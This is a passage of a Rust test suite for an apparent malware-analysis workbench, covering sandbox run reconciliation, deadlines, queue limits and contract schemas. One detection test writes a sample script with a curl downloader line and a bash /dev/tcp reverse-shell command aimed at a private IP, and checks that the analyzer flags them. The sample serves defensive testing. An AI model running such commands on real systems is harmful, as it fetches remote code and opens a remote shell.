            assert!(!request_is_left_over(&marker, &name, &run("run_a", waiting)), "{waiting}");
        }
        assert!(!request_is_left_over(&marker, &name, &run("run_b", "timed_out")), "another run's");
        assert!(!request_is_left_over(&marker, "other.request", &run("run_a", "timed_out")));
        assert!(!request_is_left_over(&json!({"run_id": "run_a", "route": "linux-sandbox"}), &name, &run("run_a", "timed_out")));
        assert!(!request_is_left_over(&json!(null), &name, &run("run_a", "timed_out")), "an empty marker names no run");
    }

    #[test]
    fn windows_rejections_belong_to_one_run_and_route() {
        let marker = json!({"run_id":"run_a","route":"windows-sandbox","code":"store-unavailable"});
        assert!(windows_rejection(&marker, "run_a", "windows-sandbox").unwrap().contains("unavailable"));
        assert_eq!(windows_rejection(&marker, "run_b", "windows-sandbox"), None);
        assert_eq!(windows_rejection(&marker, "run_a", "browser-check"), None);
    }

    #[test]
    fn a_sandbox_result_belongs_only_to_the_run_it_names() {
        // APIARY#4582: four runs of one sample; the host made one result, for
        // the first. Only that run may take it.
        let linux = json!({"job": "linux-20261212T225501Z-26a34c7d6ddb", "run_id": "",
            "run_options": {"requested": {"run_id": "run_first"}}});
        assert!(belongs_to_run(&linux, "run_first", "linux-sandbox"));
        assert!(!belongs_to_run(&linux, "run_second", "linux-sandbox"));
        let windows = json!({"run_id": "run_w"});
        assert!(belongs_to_run(&windows, "run_w", "windows-sandbox"));
        assert!(!belongs_to_run(&windows, "run_x", "browser-check"));
        // A result that names no run (a capture queued without a run, or an
        // older result) completes no run on a route whose marker names it.
        let unnamed = json!({"job": "linux-x", "run_options": null});
        for route in ["linux-sandbox", "windows-sandbox", "browser-check"] {
            assert!(!belongs_to_run(&unnamed, "run_first", route), "{route}");
        }
        // GHOSTS writes an empty marker; its results are matched by time.
        assert!(belongs_to_run(&unnamed, "run_first", "windows-ghosts"));
        // A queue job (status.json) names its run at the top level.
        assert!(belongs_to_run(&json!({"run_id": "run_second", "state": "failed"}), "run_second", "linux-sandbox"));
    }

    #[test]
    fn a_late_result_of_the_first_attempt_does_not_end_the_second() {
        // APIARY#4697/#4708: given up at its deadline, retried, and then the
        // host finishes the first request.
        let now = chrono::Utc::now();
        let ago = |minutes: i64| (now - chrono::Duration::minutes(minutes)).to_rfc3339();
        let ahead = (now + chrono::Duration::minutes(30)).to_rfc3339();
        let sha = "ab".repeat(32);
        let mut run = WorkbenchRun {
            id: "run_a".into(),
            payload_sha256: sha.clone(),
            created_at: ago(40),
            children: vec![WorkbenchChild {
                analyzer_id: "linux-sandbox".into(),
                state: "timed_out".into(),
                started_at: ago(39),
                created_at: ago(40),
                attempts: 1,
                ..Default::default()
            }],
            ..Default::default()
        };
        crate::run_attempts::open(&mut run, 0, Default::default());
        track_attempts(&mut run, &[]);
        let child = &mut run.children[0];
        (child.attempts, child.state, child.created_at) = (2, "claimed".into(), ago(5));
        (child.deadline, child.queue_deadline) = (ahead.clone(), ahead);
        child.started_at.clear();
        crate::run_attempts::open(&mut run, 0, Default::default());
        let result = |job: &str, taken: i64, ended: i64, attempt: Value| {
            json!({"job": job, "sha256": sha, "run_id": "run_a", "attempt": attempt, "requested_at": ago(taken),
                "started_at": ago(taken), "completed_at": ago(ended), "run_status": "completed", "risk_score": 5})
        };
        let first = result("linux-20261227T140000Z-abababababab", 39, 3, Value::Null);
        let (run, _) = reconcile_observations(run, std::slice::from_ref(&first), &json!({}));
        assert_eq!(run.children[0].state, "claimed");
        assert_eq!(run.attempt_log[0].job, first["job"].as_str().unwrap());
        assert_eq!((run.attempt_log[0].state.as_str(), run.attempt_log[1].state.as_str()), ("timed_out", ""));
        // The second result says which attempt it is.
        let second = result("linux-20261227T143000Z-abababababab", 4, 1, json!(2));
        let (run, _) = reconcile_observations(run, &[first.clone(), second.clone()], &json!({}));
        assert_eq!((run.children[0].state.as_str(), run.children[0].job.as_str()), ("completed", second["job"].as_str().unwrap()));
        assert_eq!((run.attempt_log[1].state.as_str(), run.attempt_log[1].finished_source.as_str()), ("completed", "host"));
        assert!(run.cleanup_pending, "both wait for their host");

        // The purge takes both jobs' files, and a share shows none of it.
        let none = Referenced { results: Default::default(), tools: Default::default() };
        let (artifacts, _) = plan_artifacts(&run, &none, |_, _, _| None);
        assert_eq!(artifacts.len(), 2);
        let shared = crate::run_shares::redacted_view(&run, &Default::default()).to_string();
        for word in ["attempt", "cleanup", "admission", "linux-2026"] {
            assert!(!shared.contains(word), "{word}");
        }
    }

    #[test]
    fn a_waiting_sandbox_child_keeps_its_deadlines_while_the_host_runs_another() {
        // #4621: nine Windows runs queued within two minutes; the host runs one
        // at a time. A child waiting behind a running one keeps both deadlines
        // ahead of now and says why.
        let now = chrono::Utc::now();
        let created = now - chrono::Duration::minutes(40);
        let mut child = WorkbenchChild {
            analyzer_id: "windows-sandbox".into(),
            state: "queued".into(),
            options: crate::workbench_domain::default_options("windows-sandbox"),
            created_at: created.to_rfc3339(),
            deadline: (created + chrono::Duration::minutes(30)).to_rfc3339(),
            queue_deadline: (created + chrono::Duration::minutes(15)).to_rfc3339(),
            ..Default::default()
        };
        pace_serial_child(&mut child, RouteLoad { running: 1, waiting: 3, ..Default::default() }, now);
        assert_eq!(child.queue_deadline, (now + chrono::Duration::seconds(900)).to_rfc3339());
        assert_eq!(child.deadline, (now + chrono::Duration::seconds(1800)).to_rfc3339());
        assert_eq!(child.reason, "waiting for the host-side worker: it is running another run of this route, 3 more waiting");
        assert!(child.started_at.is_empty());
        // The host idle and the request still not taken: the queue age runs
        // from the last time the host was busy, and then times the child out.
        let later = now + chrono::Duration::minutes(20);
        pace_serial_child(&mut child, RouteLoad::default(), later);
        assert!(child.queue_deadline.as_str() < later.to_rfc3339().as_str());
        // A running marker that never goes away holds it no longer than the cap.
        let stale = created + HOST_QUEUE_WAIT_CAP + chrono::Duration::minutes(1);
        let before = child.queue_deadline.clone();
        pace_serial_child(&mut child, RouteLoad { running: 1, waiting: 0, ..Default::default() }, stale);
        assert_eq!(child.queue_deadline, before);
    }

    #[test]
    fn a_sandbox_childs_analysis_time_counts_from_when_the_host_starts_it() {
        let now = chrono::Utc::now();
        let mut child = WorkbenchChild {
            analyzer_id: "windows-sandbox".into(),
            state: "claimed".into(),
            options: crate::workbench_domain::default_options("windows-sandbox"),
            deadline: (now - chrono::Duration::minutes(5)).to_rfc3339(),
            ..Default::default()
        };
        pace_serial_child(&mut child, RouteLoad { running: 0, waiting: 4, ..Default::default() }, now);
        assert_eq!(child.started_at, now.to_rfc3339());
        assert_eq!(child.deadline, (now + chrono::Duration::seconds(1800)).to_rfc3339());
        // Only the first sighting moves it.
        let deadline = child.deadline.clone();
        child.state = "running".into();
        pace_serial_child(&mut child, RouteLoad::default(), now + chrono::Duration::minutes(10));
        assert_eq!(child.deadline, deadline);
    }

    #[test]
    fn a_real_network_child_waits_while_the_other_route_holds_the_egress_gateway() {
        // #4641: a guarded Linux run queued behind a Windows guarded run is held
        // back by its worker; its deadlines move and the reason says why.
        let now = chrono::Utc::now();
        let created = now - chrono::Duration::minutes(40);
        let mut child = WorkbenchChild {
            analyzer_id: "linux-sandbox".into(),
            state: "claimed".into(),
            options: crate::workbench_domain::default_options("linux-sandbox"),
            created_at: created.to_rfc3339(),
            deadline: (created + chrono::Duration::minutes(30)).to_rfc3339(),
            queue_deadline: (created + chrono::Duration::minutes(15)).to_rfc3339(),
            run_options: Some(crate::run_options::RunOptions { network_mode: "guarded".into(), ..Default::default() }),
            ..Default::default()
        };
        assert!(uses_egress_gateway(&child));
        pace_serial_child(&mut child, RouteLoad { egress: 1, ..Default::default() }, now);
        assert_eq!(child.queue_deadline, (now + chrono::Duration::seconds(900)).to_rfc3339());
        assert!(child.started_at.is_empty());
        assert_eq!(
            child.reason,
            "waiting for the egress gateway: the other sandbox route is running a run (one real-network run at a time)"
        );
        child.run_options = Some(crate::run_options::RunOptions { network_mode: "fakenet".into(), ..Default::default() });
        assert!(!uses_egress_gateway(&child), "the fake modes never wait for the egress gateway");
        assert_eq!(egress_peer_route("browser-check"), Some("linux-sandbox"));
        assert_eq!(egress_peer_route("ghidra"), None);
    }

    #[test]
    fn a_spool_counts_the_other_runs_requests_only() {
        let own = "a".repeat(64);
        let names = [
            format!("{own}.request.running"),
            format!("{}.request", "b".repeat(64)),
            format!("{}.request", "f".repeat(64)),
            format!("{}.request.running", "c".repeat(64)),
            format!("{}.request.failed", "d".repeat(64)),
            format!("{}.request.missing-sample", "e".repeat(64)),
        ];
        assert_eq!(spool_load(names.iter().map(String::as_str), &own), RouteLoad { running: 1, waiting: 2, ..Default::default() });
    }

    #[test]
    fn the_sandbox_envelope_keeps_the_requested_run_id() {
        let body = br#"{"sha256":"aa","job":"linux-1","run_options":{"requested":{"run_id":"run_ab","network_mode":"tor"},"applied":{}},"timeline":[1,2]}"#;
        let value = Value::Object(result_envelope::parse(body, SANDBOX_FIELDS).expect("object"));
        assert_eq!(named_run_id(&value), Some("run_ab"));
    }
    use crate::payload_kind::classify_payload;
    use super::*;
    use crate::workbench_domain::WorkbenchChild;
    use std::sync::Mutex;

    // PAYLOAD_DIRS is process-global; no other test in this crate reads it
    // (confirmed by grep before adding this), but serialize this module's
    // own tests against each other in case more are added later.
    static PAYLOAD_DIRS_LOCK: Mutex<()> = Mutex::new(());

    fn new_deterministic_child() -> WorkbenchChild {
        let now = chrono::Utc::now().to_rfc3339();
        WorkbenchChild {
            analyzer_id: "deterministic".into(),
            display_name: "Deterministic local analysis".into(),
            state: "queued".into(),
            created_at: now.clone(),
            updated_at: now.clone(),
            deadline: now.clone(),
            queue_deadline: now,
            attempts: 1,
            ..Default::default()
        }
    }

    #[test]
    fn completed_sandbox_child_keeps_findings_without_a_score() {
        let mut child = new_deterministic_child();
        child.analyzer_id = "linux-sandbox".into();
        let run = WorkbenchRun {
            id: "run_one".into(),
            payload_sha256: "a".repeat(64),
            children: vec![child],
            ..Default::default()
        };
        let result = json!({
            "job":"linux-1", "run_id":run.id, "sha256":run.payload_sha256,
            "completed_at":run.children[0].created_at, "run_status":"completed",
            "techniques":[{"id":"T1000"}]
        });
        let (updated, _) = reconcile_observations(run, &[result], &Value::Null);
        assert_eq!(updated.state, "completed");
        assert_eq!(updated.children[0].summary, "assessment unavailable; 1 ATT&CK technique(s)");
    }

    #[test]
    fn queue_state_preserves_aliases_and_rejects_unrecognized_words() {
        for (raw, expected) in [
            (" QUEUED ", "queued"), ("Pending", "queued"), ("Claimed", "claimed"),
            (" RuNning ", "running"), ("Failed", "failed"), (" ERROR ", "failed"),
            ("", "unknown"), ("  ", "unknown"), ("paused", "unknown"), ("completed", "unknown"),
        ] {
            assert_eq!(normalize_queue_state(raw), expected, "{raw:?}");
        }
    }

    #[test]
    fn unknown_queue_state_waits_for_worker_evidence_before_retry() {
        let mut child = new_deterministic_child();
        child.analyzer_id = "linux-sandbox".into();
        child.created_at = "2026-01-01T00:00:00Z".into();
        child.deadline = "2026-01-01T00:10:00Z".into();
        child.options = workbench_domain::default_options("linux-sandbox");
        child.options.retry_limit = 3;
        child.retryable = true;
        let mut run = WorkbenchRun {
            id: "run_one".into(),
            payload_sha256: "a".repeat(64),
            children: vec![child, WorkbenchChild { state: "completed".into(), ..Default::default() }],
            ..Default::default()
        };
        let status = |state: Value| json!({"jobs": [{
            "run_id": "run_one", "sha256": "a".repeat(64), "requested_at": "2026-01-01T00:01:00Z", "state": state
        }]});
        for raw in [Value::Null, json!("  "), json!("future\n".repeat(100))] {
            (run, _) = reconcile_observations(run, &[], &status(raw));
            let observed = &run.children[0];
            assert_eq!(observed.state, "unknown");
            assert!(!observed.retryable && !observed.cancelable);
            assert!(observed.started_at.is_empty());
            assert!(observed.reason.len() <= 100 && !observed.reason.contains('\n'));
            assert_eq!(run.state, "unknown");
            assert!(!workbench_domain::is_terminal_state(&run.state));
        }
        assert!(run.children[0].reason.contains("future"));
        (run, _) = reconcile_observations(run, &[], &Value::Null);
        assert_eq!(run.state, "unknown");
        assert!(!run.children[0].retryable);
        (run, _) = reconcile_observations(run, &[], &status(json!("running")));
        assert_eq!(run.state, "running");
        assert!(!run.children[0].started_at.is_empty());
        assert_eq!(run.children[0].attempts, 1);
    }

    /// A child left queued past its own queue deadline must reconcile to a
    /// terminal state. Observed live on a real run: a revdeck child sat
    /// "queued" for 24 hours against a 30-minute max_queue_age with
    /// updated_at frozen at creation, because nothing reconciles a run except
    /// an explicit fetch of it. This pins the half that is supposed to work,
    /// so a regression here is caught rather than only showing up as an
    /// unabortable run.
    #[test]
    fn a_child_past_its_queue_deadline_reconciles_to_terminal() {
        let past = (chrono::Utc::now() - chrono::Duration::hours(2)).to_rfc3339();
        let mut child = new_deterministic_child();
        child.analyzer_id = "revdeck".into();
        child.state = "queued".into();
        child.created_at = past.clone();
        child.updated_at = past.clone();
        child.queue_deadline = past.clone();
        child.deadline = past;
        child.cancelable = true;

        let run = WorkbenchRun {
            children: vec![child],
            ..Default::default()
        };
        let (reconciled, _) = reconcile_run(run);
        let child = &reconciled.children[0];

        assert!(
            workbench_domain::is_terminal_state(&child.state),
            "expected a terminal state, got {:?} -- an expired child that stays \
             queued is exactly the stuck run an operator cannot abort",
            child.state
        );
        assert_eq!(child.state, "timed_out");
        assert!(!child.cancelable, "a timed-out child is no longer cancelable");
    }

    /// Mirrors dashboard/workbench_test.go's
    /// TestWorkbenchDeterministicRunAndIdempotency: submits a payload with
    /// real reverse-shell/downloader content (plus a synthetic pre-scanned
    /// YARA match, standing in for a real analysis/yara/scanner.py hit)
    /// through the "deterministic" analyzer dispatch and asserts a
    /// completed state carrying real entropy/IOC/rule/YARA-informed risk
    /// data — the regression this fix closes always returned
    /// Err("deterministic analysis is not yet implemented in this tier")
    /// here instead.
    #[test]
    fn deterministic_analyzer_completes_with_real_entropy_ioc_and_yara_data() {
        let _guard = PAYLOAD_DIRS_LOCK.lock().unwrap();

        let dir = std::env::temp_dir().join(format!(
            "wb-deterministic-test-{}-{:?}",
            std::process::id(),
            std::thread::current().id()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let hash = "a".repeat(64);
        let sample = b"#!/bin/sh\n\
            curl http://example.invalid/x -o /tmp/x\n\
            bash -i >& /dev/tcp/10.0.0.5/4444 0>&1\n";
        std::fs::write(dir.join(&hash), sample).unwrap();
        // SAFETY: serialized by PAYLOAD_DIRS_LOCK above; no other test in
        // this crate reads PAYLOAD_DIRS.
        unsafe {
            std::env::set_var("PAYLOAD_DIRS", dir.to_str().unwrap());
        }

        let classification = classify_payload(sample);
        let mut child = new_deterministic_child();
        let yara_matches = vec!["Suspected_Reverse_Shell".to_string()];
        let result = submit_child(&hash, &classification, &mut child, &yara_matches, &Default::default());

        unsafe {
            std::env::remove_var("PAYLOAD_DIRS");
        }
        std::fs::remove_dir_all(&dir).ok();

        assert!(result.is_ok(), "expected a completed result, got {result:?}");
        assert_eq!(child.state, "completed");
        assert_eq!(child.result_url, format!("/payload-analysis/{hash}"));
        // The full result is kept on the child, so the page can show it
        // without re-running the analysis.
        assert!(child.result["risk_score"].is_i64(), "risk kept: {}", child.result);
        assert!(child.result["iocs"].is_array(), "iocs kept: {}", child.result);
        assert!(child.result["rules"].is_array(), "rule matches kept: {}", child.result);
        assert!(!child.retryable);
        assert!(!child.cancelable);
        // Real IOC extraction (the URL and the IP literal in the sample)
        // and real rule matches (network_downloader, reverse_shell_pattern)
        // must both be non-zero, and the YARA match must have pushed the
        // score to the higher (40-point) boost tier.
        assert!(
            child.summary.contains("2 IOC(s)") || child.summary.contains("3 IOC(s)"),
            "summary did not report real IOC data: {}",
            child.summary
        );
        assert!(
            child.summary.contains("2 rule match(es)"),
            "summary did not report real rule-match data: {}",
            child.summary
        );
        assert!(
            child.summary.starts_with("risk 100/100 (critical)"),
            "summary did not reflect the YARA-boosted risk score: {}",
            child.summary
        );
    }

    fn spool(name: &str) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join(format!("wb-spool-{name}-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn queued_child(analyzer_id: &str) -> WorkbenchChild {
        WorkbenchChild { analyzer_id: analyzer_id.into(), state: "queued".into(), ..new_deterministic_child() }
    }

    fn marker_run(run_id: &str, owner: &str) -> crate::run_options::MarkerRun {
        let mut run = crate::run_options::MarkerRun::new(run_id, "", chrono::Utc::now());
        run.owner = owner.into();
        run
    }

    #[test]
    fn a_ghosts_request_belongs_to_one_run_and_names_its_target() {
        let _guard = PAYLOAD_DIRS_LOCK.lock().unwrap();
        let dir = spool("ghosts");
        // SAFETY: serialized by PAYLOAD_DIRS_LOCK above.
        unsafe { std::env::set_var("GHOSTS_SANDBOX_REQUEST_DIR", &dir) };
        let hash = "e".repeat(64);
        let classification = classify_payload(b"MZ\x90\x00");
        let submit = |run_id: &str| {
            let mut child = queued_child("windows-ghosts");
            let result = submit_child(&hash, &classification, &mut child, &[], &marker_run(run_id, "alice"));
            (result, child)
        };
        let (first, first_child) = submit("run_first");
        let (second, second_child) = submit("run_second");
        let marker = std::fs::read_to_string(dir.join(format!("{hash}.request"))).unwrap_or_default();
        unsafe { std::env::remove_var("GHOSTS_SANDBOX_REQUEST_DIR") };
        std::fs::remove_dir_all(&dir).ok();

        assert!(first.is_ok(), "{first:?}");
        // The cancel guard matches on the child's target.
        assert_eq!(first_child.target_hash, hash);
        assert!(marker.contains("run_first"), "the marker names its run: {marker:?}");
        // So a second run cannot come to depend on a request the first may remove.
        assert!(second.unwrap_err().contains("already waiting"));
        assert!(second_child.target_hash.is_empty());
    }

    #[test]
    fn one_accounts_runs_cannot_take_the_whole_ghidra_queue() {
        let _guard = PAYLOAD_DIRS_LOCK.lock().unwrap();
        let dir = spool("ghidra-share");
        // SAFETY: serialized by PAYLOAD_DIRS_LOCK above.
        unsafe { std::env::set_var("GHIDRA_REQUEST_DIR", &dir) };
        let classification = classify_payload(b"MZ\x90\x00");
        let submit = |n: usize, owner: &str| {
            let hash = format!("{n:064x}");
            submit_child(&hash, &classification, &mut queued_child("ghidra"), &[], &marker_run("run_x", owner))
        };
        let share = crate::caller_limits::GHIDRA_WAITING_PER_CALLER;
        for n in 0..share {
            submit(n, "queue-filler").expect("within the share");
        }
        let refused = submit(share, "queue-filler");
        let other = submit(share + 1, "another-account");
        unsafe { std::env::remove_var("GHIDRA_REQUEST_DIR") };
        std::fs::remove_dir_all(&dir).ok();

        assert!(refused.unwrap_err().contains("already waiting"));
        assert!(other.is_ok(), "{other:?}");
    }

    /// A retried request is its owner's, like the first one: it counts toward
    /// the same share of the queue.
    #[test]
    fn a_retried_request_keeps_the_runs_owner() {
        let run = WorkbenchRun { id: "run_x".into(), owner: "alice".into(), ..Default::default() };
        let marker_run = marker_run_of(&run);
        assert_eq!((marker_run.run_id.as_str(), marker_run.owner.as_str()), ("run_x", "alice"));
    }

    #[test]
    fn archived_runs_count_toward_the_accounts_share_of_the_store() {
        let _guard = PAYLOAD_DIRS_LOCK.lock().unwrap();
        let dir = spool("retained");
        let hash = "f".repeat(64);
        std::fs::write(dir.join(&hash), b"#!/bin/sh\necho hi\n").unwrap();
        // SAFETY: serialized by PAYLOAD_DIRS_LOCK above.
        unsafe { std::env::set_var("PAYLOAD_DIRS", &dir) };
        let limit = workbench_domain::MAX_RETAINED_PER_OWNER;
        let runtime = tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap();
        let answer = runtime.block_on(async {
            use crate::caller_limits_router_tests::{state, store};
            let state = state(&store(limit as u64, limit).await);
            let request = CreateRunRequest {
                payload_sha256: hash.clone(),
                target_url: String::new(),
                url_mode: String::new(),
                tools: Vec::new(),
                owner: "archiver".into(),
                recipe_id: String::new(),
                recipe_revision: 0,
                recipe_name: String::new(),
                analyzers: vec![WorkbenchSelection { analyzer_id: "deterministic".into(), ..Default::default() }],
                privacy: Default::default(),
                repeats: None,
            };
            create_run(&state, request).await
        });
        unsafe { std::env::remove_var("PAYLOAD_DIRS") };
        std::fs::remove_dir_all(&dir).ok();

        match answer {
            Err(CreateRunError::Validation(message)) => {
                assert!(message.contains("archived ones included"), "{message}")
            }
            Err(CreateRunError::Storage(error)) => panic!("storage: {error}"),
            Err(_) => panic!("refused for another reason"),
            Ok((run, _)) => panic!("queued {}", run.id),
        }
    }

    #[test]
    fn a_run_records_the_size_of_its_sample() {
        let _guard = PAYLOAD_DIRS_LOCK.lock().unwrap();
        let dir = spool("sized");
        let hash = "e".repeat(64);
        std::fs::write(dir.join(&hash), b"#!/bin/sh\necho hi\n").unwrap();
        // SAFETY: serialized by PAYLOAD_DIRS_LOCK above.
        unsafe { std::env::set_var("PAYLOAD_DIRS", &dir) };
        let runtime = tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap();
        let prepared = runtime.block_on(async {
            use crate::caller_limits_router_tests::{state, store};
            let state = state(&store(0, 0).await);
            let request = CreateRunRequest {
                payload_sha256: hash.clone(),
                target_url: String::new(),
                url_mode: String::new(),
                tools: Vec::new(),
                owner: "sizer".into(),
                recipe_id: String::new(),
                recipe_revision: 0,
                recipe_name: String::new(),
                analyzers: vec![WorkbenchSelection { analyzer_id: "deterministic".into(), ..Default::default() }],
                privacy: Default::default(),
                repeats: None,
            };
            prepare(&state, request).await
        });
        unsafe { std::env::remove_var("PAYLOAD_DIRS") };
        std::fs::remove_dir_all(&dir).ok();

        let Ok(prepared) = prepared else { panic!("not prepared") };
        let run = planned_run(prepared, "run_sized".into(), "sizer", &[]);
        assert_eq!(run.payload_bytes, Some(18));
    }

    #[test]
    fn deterministic_analyzer_fails_cleanly_for_a_missing_payload() {
        let _guard = PAYLOAD_DIRS_LOCK.lock().unwrap();
        let dir = std::env::temp_dir().join(format!(
            "wb-deterministic-missing-{}-{:?}",
            std::process::id(),
            std::thread::current().id()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        // SAFETY: serialized by PAYLOAD_DIRS_LOCK above.
        unsafe {
            std::env::set_var("PAYLOAD_DIRS", dir.to_str().unwrap());
        }

        let hash = "b".repeat(64);
        let classification = classify_payload(b"");
        let mut child = new_deterministic_child();
        let result = submit_child(&hash, &classification, &mut child, &[], &Default::default());

        unsafe {
            std::env::remove_var("PAYLOAD_DIRS");
        }
        std::fs::remove_dir_all(&dir).ok();

        assert_eq!(result, Err("deterministic analysis failed".to_string()));
    }

    /// The sandbox's published files (`contracts/sandbox/`, apiary-sandbox#45):
    /// requests, states, results and receipts are where this backend looks, and
    /// every field it reads has the type it reads it as.
    #[test]
    fn the_sandbox_contract_is_the_one_this_backend_speaks() {
        use std::collections::BTreeSet;
        let parse = |text: &str| -> Value { serde_json::from_str(text).unwrap() };
        let runs = parse(include_str!("../contracts/sandbox/runs.json"));
        let examples = parse(include_str!("../contracts/sandbox/examples.json"));
        let linux = parse(include_str!("../contracts/sandbox/linux-result.schema.json"));
        let windows = parse(include_str!("../contracts/sandbox/windows-result.schema.json"));
        let ghosts = parse(include_str!("../contracts/sandbox/ghosts-result.schema.json"));
        let cape = parse(include_str!("../contracts/sandbox/cape-result.schema.json"));
        assert_eq!(runs["format"], 1);
        assert_eq!(runs["version"].as_str().unwrap().split('.').next(), Some("1"), "a new first number means a removed or changed field");

        // Where requests go and results come from.
        let routes = [
            ("linux-sandbox", "linux-result"),
            ("windows-sandbox", "windows-result"),
            ("browser-check", "windows-result"),
            ("windows-ghosts", "ghosts-result"),
            ("cape", "cape-result"),
        ];
        assert_eq!(runs["runs"].as_array().unwrap().len(), routes.len(), "a route this backend doesn't know");
        for (route, example) in routes {
            let run = runs["runs"].as_array().unwrap().iter().find(|run| run["route"] == route).unwrap_or_else(|| panic!("no {route}"));
            assert_eq!(run["request"]["dir"], marker_root(route).unwrap().env(), "{route}");
            assert_eq!(run["request"]["name"], "{sha256}.request", "{route}");
            for (name, state) in run["states"].as_object().unwrap() {
                // Read for its reason by `windows_rejection`.
                if name == ".request.rejected" {
                    continue;
                }
                assert!(MARKER_STATES.iter().any(|(n, s, _)| n == name && state == s), "{route}: {name} {state}");
            }
            if route == "cape" {
                let (root, ending) = hash_result("cape").unwrap();
                assert_eq!(run["result"]["dir"], root.env());
                assert_eq!(run["result"]["name"], format!("{{sha256}}{ending}"));
                assert_eq!(run["receipt"]["dir"], crate::run_zip::job_root("cape-x").env());
                assert_eq!(run["receipt"]["name"], "cape-{sha256}.cleanup");
            } else {
                let job = examples[example]["job"].as_str().unwrap();
                // A receipt is read beside the result, and both are named after the job.
                assert_eq!(run["result"]["dir"], crate::run_zip::job_root(job).env(), "{route}");
                assert_eq!(run["receipt"]["dir"], run["result"]["dir"], "{route}");
                assert_eq!(run["result"]["name"], "{job}.json", "{route}");
                assert_eq!(run["receipt"]["name"], "{job}.cleanup", "{route}");
                assert!(is_result_since(&format!("{job}.json"), 1, None, 0), "{job}");
            }
        }

        // The type a field is read as, "null" aside.
        fn types(field: &Value) -> BTreeSet<&str> {
            let of = |value: &Value| match value {
                Value::String(_) => "string",
                Value::Number(_) => "integer",
                _ => "other",
            };
            if let Some(values) = field["enum"].as_array() {
                return values.iter().map(of).collect();
            }
            if !field["const"].is_null() {
                return BTreeSet::from([of(&field["const"])]);
            }
            let list = field["type"].as_array().cloned().unwrap_or_else(|| vec![field["type"].clone()]);
            list.iter().map(|t| t.as_str().unwrap_or("none")).filter(|t| *t != "null").map(|t| match t {
                "string" => "string",
                "integer" => "integer",
                "number" => "number",
                "array" => "array",
                "object" => "object",
                "boolean" => "boolean",
                _ => "other",
            }).collect()
        }
        let check = |route: &str, schema: &Value, read: &[(&str, &str)], never: &[&str]| {
            for (field, kind) in read {
                let published = &schema["properties"][field];
                if never.contains(field) {
                    assert!(published.is_null(), "{route} now writes {field}");
                } else {
                    assert_eq!(types(published), BTreeSet::from([*kind]), "{route}: {field}");
                }
            }
        };

        // What settles a sandbox child and its attempt.
        let settles = [
            ("sha256", "string"), ("job", "string"), ("run_status", "string"), ("timeout_reason", "string"),
            ("exit_status", "string"), ("failure_reason", "string"), ("requested_at", "string"),
            ("completed_at", "string"), ("started_at", "string"), ("attempt", "integer"),
            ("risk_score", "integer"), ("risk_level", "string"), ("techniques", "array"), ("route", "string"),
            ("run_id", "string"), ("run_options", "object"),
        ];
        assert_eq!(
            settles.iter().map(|(name, _)| *name).collect::<BTreeSet<_>>(),
            SANDBOX_FIELDS.iter().map(|(name, _)| *name).collect(),
            "list every field the reconcile reads"
        );
        check("linux", &linux, &settles, &["route"]);
        check("windows", &windows, &settles, &[]);
        check("ghosts", &ghosts, &settles, &["timeout_reason", "attempt", "risk_score", "risk_level", "techniques", "run_id", "run_options"]);

        // What the report views read.
        let shown = [
            ("artifacts", "object"), ("behaviour", "object"), ("changed_files", "array"), ("classification", "object"),
            ("duration_seconds", "number"), ("files_written", "array"), ("hashes", "object"), ("ids", "object"),
            ("iocs", "object"), ("netgw", "object"), ("network_summary", "object"), ("recording", "object"),
            ("replay", "object"), ("sample_process_found", "boolean"), ("screenshots", "array"), ("target", "object"),
            ("webpages", "object"),
        ];
        check("linux", &linux, &shown, &["behaviour", "sample_process_found", "screenshots", "webpages"]);
        check("windows", &windows, &shown, &[]);
        for (route, schema) in [("linux", &linux), ("windows", &windows), ("cape", &cape)] {
            let netgw = &schema["properties"]["netgw"]["properties"];
            assert_eq!(types(&netgw["mode"]), BTreeSet::from(["string"]), "{route}");
            assert_eq!(types(&netgw["mitm"]["properties"]["flows"]), BTreeSet::from(["array"]), "{route}");
            assert_eq!(types(&netgw["mitm"]["properties"]["flow_count"]), BTreeSet::from(["integer"]), "{route}");
            let replay = &schema["properties"]["replay"]["properties"];
            assert_eq!(types(&replay["recorded"]), BTreeSet::from(["boolean"]), "{route}");
            assert_eq!(types(&replay["file"]), BTreeSet::from(["string"]), "{route}");
        }

        // A run's own result and no other's.
        let run_id = examples["linux-result"]["run_id"].as_str().unwrap();
        for (route, example) in [("linux-sandbox", "linux-result"), ("windows-sandbox", "windows-result")] {
            assert!(belongs_to_run(&examples[example], run_id, route), "{route}");
            assert!(!belongs_to_run(&examples[example], "run_other", route), "{route}");
        }
        assert_eq!(named_run_id(&examples["ghosts-result"]), None);

        // CAPE's result, read through the same envelope as the reconcile.
        assert_eq!(
            [("exit_status", "string"), ("requested_at", "string"), ("completed_at", "string"), ("score", "number"), ("category", "string"), ("signatures", "array"), ("error", "string")]
                .iter()
                .filter(|(field, kind)| types(&cape["properties"][field]) != BTreeSet::from([*kind]))
                .count(),
            0
        );
        let envelope = |name: &str| Value::Object(result_envelope::parse(examples[name].to_string().as_bytes(), RESULT_FIELDS).unwrap());
        assert_eq!(cape_outcome(&envelope("cape-result")), ("completed".into(), String::new(), "malscore 1.5; 1 signature(s); file".into()));
        let (state, reason, _) = cape_outcome(&envelope("cape-failure"));
        assert_eq!((state.as_str(), reason.as_str()), ("failed", "the analysis could not start"));

        // Why a Windows request was refused.
        let rejection = &examples["rejection"];
        let schema = parse(include_str!("../contracts/sandbox/rejection.schema.json"));
        for code in schema["properties"]["code"]["enum"].as_array().unwrap() {
            let mut refused = rejection.clone();
            refused["code"] = code.clone();
            assert!(windows_rejection(&refused, refused["run_id"].as_str().unwrap(), refused["route"].as_str().unwrap()).is_some(), "{code}");
        }

        // The queues.
        let queue = parse(include_str!("../contracts/sandbox/queue-status.schema.json"));
        let job = &queue["properties"]["jobs"]["items"]["properties"];
        for state in job["state"]["enum"].as_array().unwrap() {
            assert_ne!(normalize_queue_state(state.as_str().unwrap()), "unknown", "{state}");
        }
        for field in ["sha256", "requested_at", "run_id"] {
            assert_eq!(types(&job[field]), BTreeSet::from(["string"]), "{field}");
        }
        for field in ["worker_state", "updated_at"] {
            assert_eq!(types(&queue["properties"][field]), BTreeSet::from(["string"]), "{field}");
        }
        let capes = parse(include_str!("../contracts/sandbox/cape-status.schema.json"));
